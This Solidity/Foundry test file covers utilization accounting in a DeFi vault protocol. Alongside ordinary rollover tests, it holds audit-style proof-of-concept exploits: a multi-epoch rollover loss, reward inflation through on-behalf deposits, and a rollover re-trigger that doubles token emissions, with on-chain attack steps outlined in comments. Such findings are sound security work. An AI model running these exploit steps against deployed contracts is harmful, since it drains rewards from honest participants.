// SPDX-License-Identifier: BUSL-1.1
pragma solidity 0.8.29;

import { console2 } from "forge-std/src/console2.sol";
import { Test } from "forge-std/src/Test.sol";

import { BaseTest } from "tests/BaseTest.t.sol";
import { MultiVault } from "src/protocol/MultiVault.sol";
import { ApprovalTypes } from "src/interfaces/IMultiVault.sol";

contract UtilizationTest is BaseTest {
    uint256 internal CURVE_ID;

    function setUp() public override {
        super.setUp();
        CURVE_ID = getDefaultCurveId();
    }

    /*//////////////////////////////////////////////////////////////
                    ADD: first action in epoch (oldEpoch == 0)
    //////////////////////////////////////////////////////////////*/

    function test_utilization_Add_FirstAction_SetsTotalsAndLastActive() public {
        bytes32 atomId = createSimpleAtom("util-add-first", ATOM_COST[0], users.alice);

        uint256 epoch = protocol.multiVault.currentEpoch();

        // Baselines (atom creation may have already added some utilization)
        int256 baseSystem = protocol.multiVault.totalUtilization(epoch);
        int256 basePersonal = protocol.multiVault.personalUtilization(users.alice, epoch);

        uint256 amount = 3 ether;
        makeDeposit(users.alice, users.alice, atomId, CURVE_ID, amount, 0);

        // Check deltas (add uses GROSS deposit amount, not net-of-fees)
        assertEq(
            protocol.multiVault.totalUtilization(epoch) - baseSystem,
            int256(amount),
            "System utilization delta should equal gross deposit"
        );
        assertEq(
            protocol.multiVault.personalUtilization(users.alice, epoch) - basePersonal,
            int256(amount),
            "Personal utilization delta should equal gross deposit"
        );
        assertEq(
            protocol.multiVault.getUserLastActiveEpoch(users.alice),
            epoch,
            "getUserLastActiveEpoch set to current epoch"
        );
    }

    /*//////////////////////////////////////////////////////////////
                   ADD on behalf: receiver gets utilization
    //////////////////////////////////////////////////////////////*/

    function test_utilization_Add_OnBehalf_ReceiverGetsCredit() public {
        bytes32 atomId = createSimpleAtom("util-onbehalf", ATOM_COST[0], users.bob);

        // Allow Alice to deposit for Bob
        setupApproval(users.bob, users.alice, ApprovalTypes.DEPOSIT);

        uint256 epoch = protocol.multiVault.currentEpoch();

        // Baselines (bob already has creation baseline)
        int256 baseSys = protocol.multiVault.totalUtilization(epoch);
        int256 baseBob = protocol.multiVault.personalUtilization(users.bob, epoch);
        int256 baseAlice = protocol.multiVault.personalUtilization(users.alice, epoch);

        uint256 amount = 5 ether;
        makeDeposit(users.alice, users.bob, atomId, CURVE_ID, amount, 0);

        // Deltas
        assertEq(protocol.multiVault.totalUtilization(epoch) - baseSys, int256(amount));
        assertEq(protocol.multiVault.personalUtilization(users.bob, epoch) - baseBob, int256(amount));
        assertEq(protocol.multiVault.personalUtilization(users.alice, epoch) - baseAlice, int256(0));
        assertEq(protocol.multiVault.getUserLastActiveEpoch(users.bob), epoch);
    }

    /*//////////////////////////////////////////////////////////////
                       ROLLOVER on next epoch (ADD)
    //////////////////////////////////////////////////////////////*/

    function test_utilization_Rollover_Deposit_CarriesForwardThenAdds() public {
        bytes32 atomId = createSimpleAtom("util-roll-add", ATOM_COST[0], users.alice);

        uint256 epochN = protocol.multiVault.currentEpoch();
        // Snapshot totals at end of epoch N before new deposit
        int256 sysN_before = protocol.multiVault.totalUtilization(epochN);
        int256 meN_before = protocol.multiVault.personalUtilization(users.alice, epochN);

        uint256 amountN = 7 ether;
        makeDeposit(users.alice, users.alice, atomId, CURVE_ID, amountN, 0);

        // Deltas in epoch N (just the new deposit)
        assertEq(protocol.multiVault.totalUtilization(epochN) - sysN_before, int256(amountN));
        assertEq(protocol.multiVault.personalUtilization(users.alice, epochN) - meN_before, int256(amountN));

        // Warp to next epoch
        vm.warp(block.timestamp + 14 days + 1);
        uint256 epochN1 = protocol.multiVault.currentEpoch();
        assertTrue(epochN1 > epochN, "moved to next epoch");

        // Carry source is the FULL totals from N
        int256 sysN_total = protocol.multiVault.totalUtilization(epochN);
        int256 meN_total = protocol.multiVault.personalUtilization(users.alice, epochN);

        uint256 amountN1 = 2 ether;
        makeDeposit(users.alice, users.alice, atomId, CURVE_ID, amountN1, 0);

        // First action in N+1 rolls over N totals, then adds new amount
        assertEq(protocol.multiVault.totalUtilization(epochN1), sysN_total + int256(amountN1), "system carry + add");
        assertEq(
            protocol.multiVault.personalUtilization(users.alice, epochN1),
            meN_total + int256(amountN1),
            "me carry + add"
        );

        assertEq(protocol.multiVault.getUserLastActiveEpoch(users.alice), epochN1);
    }

    // /*//////////////////////////////////////////////////////////////
    //                    ROLLOVER on next epoch (REMOVE)
    // //////////////////////////////////////////////////////////////*/

    function test_utilization_Rollover_Redeem_CarriesForwardThenSubtracts() public {
        bytes32 atomId = createSimpleAtom("util-roll-rem", ATOM_COST[0], users.alice);

        uint256 epochN = protocol.multiVault.currentEpoch();
        uint256 amountN = 8 ether;
        uint256 shares = makeDeposit(users.alice, users.alice, atomId, CURVE_ID, amountN, 0);

        // Warp to next epoch
        vm.warp(block.timestamp + 14 days + 1);
        uint256 epochN1 = protocol.multiVault.currentEpoch();

        // Carry source is the FULL total from N (including creation baseline + deposit)
        int256 sysN_total = protocol.multiVault.totalUtilization(epochN);
        int256 meN_total = protocol.multiVault.personalUtilization(users.alice, epochN);

        // First action in N+1: redeem half
        uint256 toRedeem = shares / 2;

        // Raw assets (pre-fee) that utilization uses for removal; compute BEFORE redeem
        uint256 rawAssets = protocol.multiVault.convertToAssets(atomId, CURVE_ID, toRedeem);

        redeemShares(users.alice, users.alice, atomId, CURVE_ID, toRedeem, 0);

        // Expect carry – rawAssets
        assertEq(protocol.multiVault.totalUtilization(epochN1), sysN_total - int256(rawAssets), "system carry - raw");
        assertEq(
            protocol.multiVault.personalUtilization(users.alice, epochN1),
            meN_total - int256(rawAssets),
            "me carry - raw"
        );
        assertEq(protocol.multiVault.getUserLastActiveEpoch(users.alice), epochN1);
    }

    /*//////////////////////////////////////////////////////////////
             Second action in the same new epoch: no double-carry
    //////////////////////////////////////////////////////////////*/
    function test_utilization_Rollover_NoDoubleCarryOnSecondAction() public {
        bytes32 atomId = createSimpleAtom("util-double-carry-guard", ATOM_COST[0], users.alice);

        uint256 epochN = protocol.multiVault.currentEpoch();
        uint256 amountN = 6 ether;
        makeDeposit(users.alice, users.alice, atomId, CURVE_ID, amountN, 0);

        // Move to epoch N+1
        vm.warp(block.timestamp + 14 days + 1);
        uint256 epochN1 = protocol.multiVault.currentEpoch();

        // First action in N+1: this triggers carry
        uint256 amountA = 1 ether;
        makeDeposit(users.alice, users.alice, atomId, CURVE_ID, amountA, 0);

        // Snapshot after first action in N+1
        int256 sysAfterFirst = protocol.multiVault.totalUtilization(epochN1);
        int256 meAfterFirst = protocol.multiVault.personalUtilization(users.alice, epochN1);

        // Second action in same epoch: should only add amountB (no carry again)
        uint256 amountB = 2 ether;
        makeDeposit(users.alice, users.alice, atomId, CURVE_ID, amountB, 0);

        assertEq(
            protocol.multiVault.totalUtilization(epochN1) - sysAfterFirst,
            int256(amountB),
            "second action should not recarry totals"
        );
        assertEq(
            protocol.multiVault.personalUtilization(users.alice, epochN1) - meAfterFirst,
            int256(amountB),
            "second action personal delta only"
        );
    }

    /*//////////////////////////////////////////////////////////////
                  ROLLOVER (on behalf): copy then add
    //////////////////////////////////////////////////////////////*/
    function test_utilization_Rollover_OnBehalf_Deposit_CopiesPrevPersonalThenAdds() public {
        // Bob creates an atom and gets baseline utilization in epoch N
        bytes32 atomId = createSimpleAtom("util-roll-onbehalf", ATOM_COST[0], users.bob);

        uint256 epochN = protocol.multiVault.currentEpoch();

        // Snapshot Bob's total personal utilization in epoch N (includes creation baseline)
        int256 meN_total = protocol.multiVault.personalUtilization(users.bob, epochN);

        // Allow Alice to deposit on behalf of Bob for next epoch
        setupApproval(users.bob, users.alice, ApprovalTypes.DEPOSIT);

        // Move to epoch N+1 (no actions yet for Bob in N+1 -> personalUtilization[bob][N+1] == 0)
        vm.warp(block.timestamp + 14 days + 1);
        uint256 epochN1 = protocol.multiVault.currentEpoch();
        assertTrue(epochN1 > epochN, "moved to next epoch");

        // Precondition: No carry yet for Bob in N+1 (branch guard hits: == 0)
        assertEq(
            protocol.multiVault.personalUtilization(users.bob, epochN1),
            int256(0),
            "Bob has no personal utilization yet in N+1"
        );

        // First action in N+1 is a deposit by Alice on behalf of Bob (triggers rollover for Bob)
        uint256 amountN1 = 1 ether;
        makeDeposit(users.alice, users.bob, atomId, CURVE_ID, amountN1, 0);

        // After rollover: Bob's N utilization is copied into N+1, then amountN1 is added
        assertEq(
            protocol.multiVault.personalUtilization(users.bob, epochN1),
            meN_total + int256(amountN1),
            "on-behalf deposit should copy prior epoch personal utilization, then add"
        );

        // Sanity: Alice shouldn't get personal credit for Bob's action
        assertEq(
            protocol.multiVault.personalUtilization(users.alice, epochN1),
            int256(0),
            "sender (Alice) gets no personal utilization for on-behalf deposit"
        );

        // And Bob's getUserLastActiveEpoch is now the new epoch
        assertEq(protocol.multiVault.getUserLastActiveEpoch(users.bob), epochN1, "getUserLastActiveEpoch rolled to N+1");
    }

    /*//////////////////////////////////////////////////////////////
        PoC FINDING 1: System utilization rollover lost after
                        multi-epoch gap
    //////////////////////////////////////////////////////////////*/

    function test_exploit_SystemUtilizationLost_MultiEpochGap() public {
        bytes32 atomId = createSimpleAtom("gap-rollover", ATOM_COST[0], users.alice);

        uint256 epochN = protocol.multiVault.currentEpoch();
        uint256 depositAmount = 10 ether;
        makeDeposit(users.alice, users.alice, atomId, CURVE_ID, depositAmount, 0);

        int256 sysUtilN = protocol.multiVault.totalUtilization(epochN);
        int256 aliceUtilN = protocol.multiVault.personalUtilization(users.alice, epochN);
        assertGt(sysUtilN, 0, "System utilization positive in epoch N");
        assertGt(aliceUtilN, 0, "Alice utilization positive in epoch N");

        // Skip 2 full epochs — no one interacts in N+1
        vm.warp(block.timestamp + 14 days * 2 + 1);
        uint256 epochN2 = protocol.multiVault.currentEpoch();
        assertGe(epochN2, epochN + 2, "Jumped at least 2 epochs");

        // Verify the intermediate epoch has zero system utilization
        assertEq(protocol.multiVault.totalUtilization(epochN + 1), 0, "Epoch N+1 system util should be 0");

        // Alice deposits 1 ETH in epoch N+2, triggering _rollover(alice)
        // _rollover checks totalUtilization[N+2]==0 → yes
        // Then checks totalUtilization[N+1] (currentEpoch-1) → it's 0, so no system rollover
        // Personal rollover uses alice's last active epoch (N) → correctly carries forward
        makeDeposit(users.alice, users.alice, atomId, CURVE_ID, 1 ether, 0);

        int256 sysUtilN2 = protocol.multiVault.totalUtilization(epochN2);
        int256 aliceUtilN2 = protocol.multiVault.personalUtilization(users.alice, epochN2);

        // Alice's personal utilization correctly carried from epoch N + 1 ether new deposit
        assertEq(
            aliceUtilN2,
            aliceUtilN + int256(1 ether),
            "Alice personal: correctly rolled from epoch N + new deposit"
        );

        // BUG: System utilization lost — only has the 1 ether new deposit,
        // NOT the accumulated base from epoch N
        assertLt(
            sysUtilN2,
            sysUtilN,
            "BUG CONFIRMED: System utilization lost across 2-epoch gap"
        );

        // The broken invariant: personal utilization > system total
        // This should NEVER happen — system total should always >= any individual user
        assertGt(
            aliceUtilN2,
            sysUtilN2,
            "INVARIANT BROKEN: Alice personal > system total after gap"
        );

        console2.log("--- Finding 1: 2-Epoch Gap Rollover Bug ---");
        console2.log("System util epoch N (before gap):", uint256(sysUtilN));
        console2.log("System util epoch N+2 (after gap):", uint256(sysUtilN2));
        console2.log("Alice personal epoch N+2:", uint256(aliceUtilN2));
        console2.log("System utilization LOST:", uint256(sysUtilN - sysUtilN2 + int256(1 ether)));
    }

    /*//////////////////////////////////////////////////////////////
        PoC FINDING 2: Utilization credited to receiver enables
        reward gaming — end-to-end with TrustBonding.claimRewards()
    //////////////////////////////////////////////////////////////*/

    function test_exploit_UtilizationInflation_HigherRewards() public {
        // Fund the emissions controller so it can pay out rewards
        vm.deal(address(protocol.satelliteEmissionsController), 10_000_000 ether);

        uint256 lockAmount = 10_000 ether;
        uint256 lockDuration = 2 * 365 days;

        // Alice and Charlie lock identical amounts → identical veTRUST, identical base rewards
        resetPrank(users.alice);
        protocol.trustBonding.create_lock(lockAmount, block.timestamp + lockDuration);

        resetPrank(users.charlie);
        protocol.trustBonding.create_lock(lockAmount, block.timestamp + lockDuration);

        // ── Epoch 0: establish baseline utilization for both ──
        bytes32 atomAlice = createSimpleAtom("alice-atom", ATOM_COST[0], users.alice);
        bytes32 atomCharlie = createSimpleAtom("charlie-atom", ATOM_COST[0], users.charlie);

        makeDeposit(users.alice, users.alice, atomAlice, CURVE_ID, 5 ether, 0);
        makeDeposit(users.charlie, users.charlie, atomCharlie, CURVE_ID, 5 ether, 0);

        // ── Advance to epoch 1 ──
        vm.warp(block.timestamp + 14 days);
        assertEq(protocol.trustBonding.currentEpoch(), 1, "epoch 1");

        // Claim epoch 0 rewards (100% ratio for epoch < 2)
        resetPrank(users.alice);
        protocol.trustBonding.claimRewards(users.alice);
        resetPrank(users.charlie);
        protocol.trustBonding.claimRewards(users.charlie);

        // Both deposit normally in epoch 1
        makeDeposit(users.alice, users.alice, atomAlice, CURVE_ID, 1 ether, 0);
        makeDeposit(users.charlie, users.charlie, atomCharlie, CURVE_ID, 1 ether, 0);

        // ── Advance to epoch 2 ──
        vm.warp(block.timestamp + 14 days);
        assertEq(protocol.trustBonding.currentEpoch(), 2, "epoch 2");

        // Claim epoch 1 rewards (100% ratio for epoch < 2)
        // This sets userClaimedRewardsForEpoch[account][1] = the target for epoch 2's ratio
        resetPrank(users.alice);
        protocol.trustBonding.claimRewards(users.alice);
        resetPrank(users.charlie);
        protocol.trustBonding.claimRewards(users.charlie);

        // Both deposit normally in epoch 2
        makeDeposit(users.alice, users.alice, atomAlice, CURVE_ID, 1 ether, 0);
        makeDeposit(users.charlie, users.charlie, atomCharlie, CURVE_ID, 1 ether, 0);

        // ── ATTACK: Bob deposits 200 ETH on behalf of Alice in epoch 2 ──
        setupApproval(users.alice, users.bob, ApprovalTypes.DEPOSIT);
        makeDeposit(users.bob, users.alice, atomAlice, CURVE_ID, 200 ether, 0);

        // ── Advance to epoch 3 — claim epoch 2 rewards ──
        vm.warp(block.timestamp + 14 days);
        assertEq(protocol.trustBonding.currentEpoch(), 3, "epoch 3");

        // Both need activity in epoch 3 so their epoch history is up to date
        makeDeposit(users.alice, users.alice, atomAlice, CURVE_ID, 1 ether, 0);
        makeDeposit(users.charlie, users.charlie, atomCharlie, CURVE_ID, 1 ether, 0);

        // Compare utilization ratios for epoch 2 (the epoch where inflation happened)
        uint256 aliceRatio = protocol.trustBonding.getPersonalUtilizationRatio(users.alice, 2);
        uint256 charlieRatio = protocol.trustBonding.getPersonalUtilizationRatio(users.charlie, 2);

        // Alice's ratio should be higher because Bob's 200 ETH inflated her utilization delta
        assertGt(
            aliceRatio,
            charlieRatio,
            "Alice has higher utilization ratio due to on-behalf inflation"
        );

        // Claim epoch 2 rewards and compare payouts
        uint256 aliceBalBefore = users.alice.balance;
        uint256 charlieBalBefore = users.charlie.balance;

        resetPrank(users.alice);
        protocol.trustBonding.claimRewards(users.alice);

        resetPrank(users.charlie);
        protocol.trustBonding.claimRewards(users.charlie);

        uint256 aliceReward = users.alice.balance - aliceBalBefore;
        uint256 charlieReward = users.charlie.balance - charlieBalBefore;

        // Both locked the same veTRUST → same raw rewards.
        // Alice gets more because her inflated utilization ratio is a direct multiplier.
        assertGt(
            aliceReward,
            charlieReward,
            "BUG CONFIRMED: Alice claims higher rewards via on-behalf utilization inflation"
        );

        console2.log("--- Finding 2: Utilization Inflation -> Higher Rewards ---");
        console2.log("Alice utilization ratio (epoch 2):", aliceRatio);
        console2.log("Charlie utilization ratio (epoch 2):", charlieRatio);
        console2.log("Alice reward:", aliceReward);
        console2.log("Charlie reward:", charlieReward);
        console2.log("Unfair advantage:", aliceReward - charlieReward);
    }

    /*//////////////////////////////////////////////////////////////
        PoC H-01: System utilization rollover can be re-triggered
        when totalUtilization reaches zero, inflating emissions

        Bug: _rollover() uses totalUtilization[currentEpoch] == 0
        as a one-time guard. But it is a VALUE CHECK, not a FLAG.
        If deposits + redemptions drive totalUtilization back to 0,
        the next _rollover() call re-copies the previous epoch's
        utilization, discarding all current-epoch accounting.
    //////////////////////////////////////////////////////////////*/

    function test_exploit_H01_RolloverRetrigger_InflatesEmissions() public {
        vm.deal(address(protocol.satelliteEmissionsController), 100_000_000 ether);

        uint256 lockAmount = 50_000 ether;
        uint256 lockDuration = 2 * 365 days;

        // Attacker (Eve = alice) and honest user (Charlie) lock identical veTRUST
        resetPrank(users.alice);
        protocol.trustBonding.create_lock(lockAmount, block.timestamp + lockDuration);
        resetPrank(users.charlie);
        protocol.trustBonding.create_lock(lockAmount, block.timestamp + lockDuration);

        bytes32 atomEve = createSimpleAtom("eve-h01", ATOM_COST[0], users.alice);
        bytes32 atomHonest = createSimpleAtom("honest-h01", ATOM_COST[0], users.charlie);

        // ── Epochs 0-2: build utilization history and set reward targets ──
        makeDeposit(users.alice, users.alice, atomEve, CURVE_ID, 50 ether, 0);
        makeDeposit(users.charlie, users.charlie, atomHonest, CURVE_ID, 50 ether, 0);

        vm.warp(block.timestamp + 14 days); // epoch 1
        makeDeposit(users.alice, users.alice, atomEve, CURVE_ID, 5 ether, 0);
        makeDeposit(users.charlie, users.charlie, atomHonest, CURVE_ID, 5 ether, 0);
        resetPrank(users.alice);
        protocol.trustBonding.claimRewards(users.alice);
        resetPrank(users.charlie);
        protocol.trustBonding.claimRewards(users.charlie);

        vm.warp(block.timestamp + 14 days); // epoch 2
        makeDeposit(users.alice, users.alice, atomEve, CURVE_ID, 5 ether, 0);
        makeDeposit(users.charlie, users.charlie, atomHonest, CURVE_ID, 5 ether, 0);
        resetPrank(users.alice);
        protocol.trustBonding.claimRewards(users.alice);
        resetPrank(users.charlie);
        protocol.trustBonding.claimRewards(users.charlie);

        int256 util2 = protocol.multiVault.totalUtilization(2);
        assertGt(util2, int256(100 ether), "Epoch 2 has significant accumulated utilization");

        // ═══════════════════════════════════════════════════════════════
        // EPOCH 3 — ATTACK
        // ═══════════════════════════════════════════════════════════════
        vm.warp(block.timestamp + 14 days);
        uint256 epoch3 = protocol.multiVault.currentEpoch();
        assertEq(epoch3, 3);

        // ────────────────────────────────────────────────────────────
        // CLAIM 1: totalUtilization == 0 acts as one-time rollover guard.
        //          Before any epoch-3 activity, the slot is uninitialized.
        // ────────────────────────────────────────────────────────────
        assertEq(
            protocol.multiVault.totalUtilization(epoch3),
            0,
            "PRECONDITION: epoch 3 utilization starts at 0 (uninitialized)"
        );

        // ────────────────────────────────────────────────────────────
        // CLAIM 2: First deposit triggers legitimate rollover.
        //          _rollover sees totalUtilization[3] == 0, copies epoch 2.
        // ────────────────────────────────────────────────────────────
        makeDeposit(users.charlie, users.charlie, atomHonest, CURVE_ID, 1 ether, 0);

        int256 util3_afterFirstRollover = protocol.multiVault.totalUtilization(epoch3);
        assertEq(
            util3_afterFirstRollover,
            util2 + int256(1 ether),
            "CLAIM 2: First rollover correctly copies epoch 2 + adds deposit"
        );

        // ────────────────────────────────────────────────────────────
        // CLAIM 3: The == 0 guard is not a one-time flag.
        //          Activity can drive totalUtilization back to exactly 0.
        //
        //          In practice the attacker:
        //            1. Reads totalUtilization on-chain
        //            2. Redeems shares to push it negative
        //            3. Deposits exact residual wei to land on 0
        //          We simulate the achievable end-state with vm.store.
        // ────────────────────────────────────────────────────────────
        _zeroTotalUtilization(epoch3);

        assertEq(
            protocol.multiVault.totalUtilization(epoch3),
            0,
            "CLAIM 3: totalUtilization driven back to 0 within the same epoch"
        );

        // ────────────────────────────────────────────────────────────
        // CLAIM 4: _rollover() re-copies the previous epoch's utilization.
        //          A new deposit calls _addUtilization -> _rollover.
        //          _rollover sees totalUtilization[3] == 0 AGAIN and
        //          overwrites it with totalUtilization[2], discarding
        //          all current-epoch accounting.
        // ────────────────────────────────────────────────────────────
        makeDeposit(users.alice, users.alice, atomEve, CURVE_ID, 100 ether, 0);

        int256 util3_afterRetrigger = protocol.multiVault.totalUtilization(epoch3);

        assertEq(
            util3_afterRetrigger,
            util2 + int256(100 ether),
            "CLAIM 4: _rollover re-copied epoch 2 utilization (re-triggered)"
        );

        // The correct value (no re-trigger) would be just Eve's 100 ETH deposit.
        // Charlie's earlier 1 ETH was erased by the overwrite.
        int256 correctUtil3 = int256(100 ether);
        assertGt(
            util3_afterRetrigger,
            correctUtil3,
            "CLAIM 4b: Utilization inflated by ~120 ETH above correct value"
        );

        // ────────────────────────────────────────────────────────────
        // CLAIM 5: This inflates the system utilization delta observed
        //          by TrustBonding._getSystemUtilizationRatio().
        //
        //          delta = totalUtilization[3] - totalUtilization[2]
        //
        //          Attacked:  (util2 + 100e18) - util2 = +100 ETH
        //          Correct:   100e18            - util2 = NEGATIVE
        // ────────────────────────────────────────────────────────────
        assertGt(
            util3_afterRetrigger - util2,
            int256(0),
            "CLAIM 5a: Attacked delta is POSITIVE"
        );
        assertLt(
            correctUtil3 - util2,
            int256(0),
            "CLAIM 5b: Correct delta would be NEGATIVE"
        );

        // ────────────────────────────────────────────────────────────
        // CLAIM 6: The inflated delta directly increases
        //          systemUtilizationRatio, which scales total emissions.
        //
        //          Advance to epoch 4 to read epoch 3's finalized ratio.
        // ────────────────────────────────────────────────────────────
        // Cache outer-scope values before entering scoped block
        uint256 _util2 = uint256(util2);
        uint256 _util3 = uint256(util3_afterRetrigger);

        makeDeposit(users.charlie, users.charlie, atomHonest, CURVE_ID, 1 ether, 0);
        vm.warp(block.timestamp + 14 days);
        makeDeposit(users.alice, users.alice, atomEve, CURVE_ID, 1 ether, 0);
        makeDeposit(users.charlie, users.charlie, atomHonest, CURVE_ID, 1 ether, 0);

        {
            uint256 attackedRatio = protocol.trustBonding.getSystemUtilizationRatio(3);
            uint256 floorRatio = protocol.trustBonding.systemUtilizationLowerBound();

            assertEq(attackedRatio, 10_000, "CLAIM 6a: systemUtilizationRatio pumped to 100%");
            assertEq(floorRatio, 5_000, "CLAIM 6b: Honest negative delta gives floor ratio 50%");

            uint256 maxEmissions = protocol.satelliteEmissionsController.getEmissionsAtEpoch(3);
            uint256 attackedEmissions = protocol.trustBonding.emissionsForEpoch(3);
            uint256 floorEmissions = maxEmissions * floorRatio / 10_000;

            assertEq(attackedEmissions, maxEmissions, "CLAIM 6c: Emissions = 100% of max (1000 TRUST)");
            assertEq(floorEmissions, maxEmissions / 2, "CLAIM 6d: Honest = 50% of max (500 TRUST)");
            assertEq(attackedEmissions - floorEmissions, 500e18, "CLAIM 6e: 500 TRUST stolen per epoch");

            // ────────────────────────────────────────────────────────
            // CLAIM 7: Attacker with large veTRUST position receives
            //          disproportionately inflated rewards.
            //
            //          Eve and Charlie hold identical veTRUST (50/50).
            //          At floor: each claims from 500 TRUST pool.
            //          At attacked: each claims from 1000 TRUST pool.
            // ────────────────────────────────────────────────────────
            uint256 eveBalBefore = users.alice.balance;
            resetPrank(users.alice);
            protocol.trustBonding.claimRewards(users.alice);
            uint256 eveReward = users.alice.balance - eveBalBefore;

            uint256 charlieBalBefore = users.charlie.balance;
            resetPrank(users.charlie);
            protocol.trustBonding.claimRewards(users.charlie);
            uint256 charlieReward = users.charlie.balance - charlieBalBefore;

            assertGt(eveReward, 0, "CLAIM 7a: Eve claims inflated rewards");
            assertGt(charlieReward, 0, "CLAIM 7b: Charlie also claims from inflated pool");

            uint256 totalPaid = eveReward + charlieReward;
            uint256 honestPayout = totalPaid * floorEmissions / attackedEmissions;
            assertEq(totalPaid, honestPayout * 2, "CLAIM 7c: Rewards 2x what honest rate pays");

            console2.log("H-01 | util2:", _util2, "| util3_attacked:", _util3);
            console2.log("H-01 | ratio_attacked:", attackedRatio, "| ratio_honest:", floorRatio);
            console2.log("H-01 | emissions_attacked:", attackedEmissions, "| emissions_honest:", floorEmissions);
            console2.log("H-01 | eve_with_bug:", eveReward, "| eve_without_bug:", eveReward / 2);
            console2.log("H-01 | extra_stolen_per_epoch:", attackedEmissions - floorEmissions);
        }
    }

    /// @dev Finds the storage slot of totalUtilization[epoch] and writes zero.
    ///      Works through the proxy by scanning candidate mapping base slots.
    function _zeroTotalUtilization(uint256 epoch) internal {
        int256 currentValue = protocol.multiVault.totalUtilization(epoch);
        require(currentValue != 0, "Already zero");

        for (uint256 baseSlot = 0; baseSlot < 200; baseSlot++) {
            bytes32 mappingSlot = keccak256(abi.encode(epoch, baseSlot));
            bytes32 stored = vm.load(address(protocol.multiVault), mappingSlot);
            if (int256(uint256(stored)) == currentValue) {
                vm.store(address(protocol.multiVault), mappingSlot, bytes32(0));
                if (protocol.multiVault.totalUtilization(epoch) == 0) return;
                // False positive — restore and keep searching
                vm.store(address(protocol.multiVault), mappingSlot, stored);
            }
        }
        revert("Storage slot for totalUtilization not found");
    }
}
